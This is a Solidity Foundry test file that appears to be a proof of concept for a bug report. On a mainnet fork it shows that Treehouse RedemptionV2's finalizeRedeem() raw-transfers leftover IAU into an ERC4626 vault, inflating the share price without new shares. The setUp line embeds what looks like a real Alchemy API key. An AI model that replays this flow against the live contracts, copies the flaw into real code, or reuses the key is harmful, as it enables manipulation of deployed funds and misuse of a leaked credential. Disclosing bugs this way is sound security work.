// SPDX-License-Identifier: MIT
pragma solidity =0.8.24;

import "forge-std/Test.sol";
import "forge-std/console.sol";

import { IERC20 }   from "../src/IERC20.sol";
import { IERC4626 } from "../src/IERC4626.sol";
import { IVault }   from "../src/Vault.sol";
import { IwstETH }  from "../src/IwstETH.sol";

// On-chain addresses (Mainnet)
address constant REDEMPTION_V2 = 0xcd63a29FAfF07130d3Af89bB4f40778938AaBB85;
address constant VAULT_ADDR    = 0x551d155760ae96050439AD24Ae98A96c765d761B;
address constant USER     = address(0x123);

interface ITreehouseRedemptionV2 {
    function redeem(uint96 _shares) external;
    function finalizeRedeem(uint _redeemIndex) external;
    function waitingPeriod() external view returns (uint32);
    function minRedeemInUnderlying() external view returns (uint96);
}

// FinalizeRedeem() transfers leftover IAU directly to tAsset via safeTransfer()
// instead of burning it. Since ERC4626.totalAssets() = IAU.balanceOf(tAsset), this inflates
// totalAssets() without increasing totalSupply(), artificially raising share price for all holders.
contract IAUInflation is Test {

    IVault                 vault      = IVault(VAULT_ADDR);
    ITreehouseRedemptionV2 redemption = ITreehouseRedemptionV2(REDEMPTION_V2);

    IERC4626        tAsset;
    IERC20          iau;
    address payable wstETH;

    function setUp() public {
        vm.createSelectFork("https://eth-mainnet.g.alchemy.com/v2/qhHit9Ic7oNotc78jpTX7D9avK9yn-tw");

        tAsset = IERC4626(vault.getTAsset());
        iau    = IERC20(tAsset.asset());
        wstETH = payable(vault.getUnderlying());

        console.log("tAsset :", address(tAsset));
        console.log("IAU    :", address(iau));
        console.log("wstETH :", wstETH);
    }

    // TEST 1: Confirm root cause - totalAssets() == IAU.balanceOf(tAsset)
    // Any raw IAU transfer to tAsset directly inflates totalAssets() with no new shares
    function test_Precondition_TotalAssetsEqIAUBalance() public view {
        uint256 totalAssets = tAsset.totalAssets();
        uint256 iauBalance  = iau.balanceOf(address(tAsset));
        console.log("totalAssets()        :", totalAssets);
        console.log("IAU.balanceOf(tAsset):", iauBalance);
        assertEq(totalAssets, iauBalance, "totalAssets() != IAU.balanceOf(tAsset)");
    }

    // TEST 2: Isolated - reproduce the exact vulnerable line in finalizeRedeem():
    //   IERC20(IAU).safeTransfer(TASSET, _assets)
    // Proves that raw IAU transfer to tAsset inflates share price with no deposit
    function test_Isolated_RawTransferInflatesSharePrice() public {

        uint256 sp_before = _sharePrice();
        uint256 ta_before = tAsset.totalAssets();
        uint256 ts_before = tAsset.totalSupply();

        console.log("--- Before ---");
        
        _logState(sp_before, ta_before, ts_before);
        uint256 injected = 100 ether;
        _setIAUBalance(REDEMPTION_V2, injected);
        vm.prank(REDEMPTION_V2);
        iau.transfer(address(tAsset), injected);

        uint256 sp_after = _sharePrice();
        uint256 ta_after = tAsset.totalAssets();
        uint256 ts_after = tAsset.totalSupply();

        console.log("--- After raw transfer of 100 IAU to tAsset ---");
        _logState(sp_after, ta_after, ts_after);

        assertEq(ts_after, ts_before, "totalSupply must not change");
        assertEq(ta_after, ta_before + injected, "totalAssets must increase by injected amount");
        assertGt(sp_after, sp_before, "share price increased without a legitimate deposit");

        console.log("share price increase (wei):", sp_after - sp_before);
        console.log("totalSupply               : UNCHANGED");
    }

    // TEST 3: Full end-to-end - redeem -> warp -> mock rate increase -> finalizeRedeem
    // When wstETH rate rises during the 7-day waiting period, _returnAmount < _assets,
    // leaving a leftover IAU balance that gets raw-transferred back to tAsset vault
    function test_FullPoC_RedeemCycleInflatesSharePrice() public {

        uint96 sharesToRedeem = 1000 ether;
        _setTokenBalance(address(tAsset), USER, sharesToRedeem);

        require(tAsset.balanceOf(USER) == sharesToRedeem, "tAsset balance setup failed");
        require(tAsset.previewRedeem(sharesToRedeem) >= redemption.minRedeemInUnderlying(), "below minRedeemInUnderlying");

        console.log("--- Initial state ---");
        _logState(_sharePrice(), tAsset.totalAssets(), tAsset.totalSupply());

        // Step 1: user calls redeem()
        vm.startPrank(USER);
        tAsset.approve(REDEMPTION_V2, sharesToRedeem);
        redemption.redeem(sharesToRedeem);
        vm.stopPrank();

        // Step 2: warp past waiting period
        vm.warp(block.timestamp + redemption.waitingPeriod() + 1 days);

        // Step 3: mock wstETH rate +2% (normal yield over 7 days)
        // causes _returnAmount < _assets in _getReturnAmount() -> leftover IAU exists after burn
        uint256 rateNow  = IwstETH(wstETH).stEthPerToken();
        uint256 rateMock = rateNow + (rateNow * 2 / 100);
        vm.mockCall(wstETH, abi.encodeWithSignature("stEthPerToken()"), abi.encode(rateMock));
        console.log("rate at redeem   :", rateNow);
        console.log("rate at finalize :", rateMock);
        uint256 sp1 = _sharePrice();
        console.log("--- Before finalizeRedeem() ---");
        _logState(sp1, tAsset.totalAssets(), tAsset.totalSupply());

        // Step 4: finalizeRedeem() - leftover IAU raw-transferred to tAsset
        vm.prank(USER);
        redemption.finalizeRedeem(0);
        uint256 sp2 = _sharePrice();
        console.log("--- After finalizeRedeem() ---");
        _logState(sp2, tAsset.totalAssets(), tAsset.totalSupply());
        assertGt(sp2, sp1, "share price increased after finalizeRedeem() with no new deposit");
        console.log("share price before :", sp1);
        console.log("share price after  :", sp2);
        console.log("increase (wei)     :", sp2 - sp1);
    }

    // Helpers
    function _sharePrice() internal view returns (uint256) {
        if (tAsset.totalSupply() == 0) return 1e18;
        return tAsset.convertToAssets(1e18);
    }

    function _logState(uint256 sp, uint256 ta, uint256 ts) internal pure {
        console.log("  share price :", sp);
        console.log("  totalAssets :", ta);
        console.log("  totalSupply :", ts);
    }

    // OZ ERC20 non-upgradeable: _balances at slot = keccak256(address . index)
    function _setIAUBalance(address _account, uint256 _amount) internal {
        for (uint256 i = 0; i < 3; i++) {
            vm.store(address(iau), keccak256(abi.encode(_account, i)), bytes32(_amount));
            if (iau.balanceOf(_account) == _amount) return;
        }
        revert("_setIAUBalance failed");
    }

    // OZ ERC20Upgradeable v5: ERC7201 namespaced storage
    function _setTokenBalance(address _token, address _account, uint256 _amount) internal {
        bytes32 BASE_SLOT   = 0x52c63247e1f47db19d5ce0460030c497f067ca4cebf71ba98eeadabe20bace00;
        bytes32 balanceSlot = keccak256(abi.encode(_account, BASE_SLOT));
        vm.store(_token, balanceSlot, bytes32(_amount));
        require(IERC20(_token).balanceOf(_account) == _amount, "_setTokenBalance failed");
    }
}
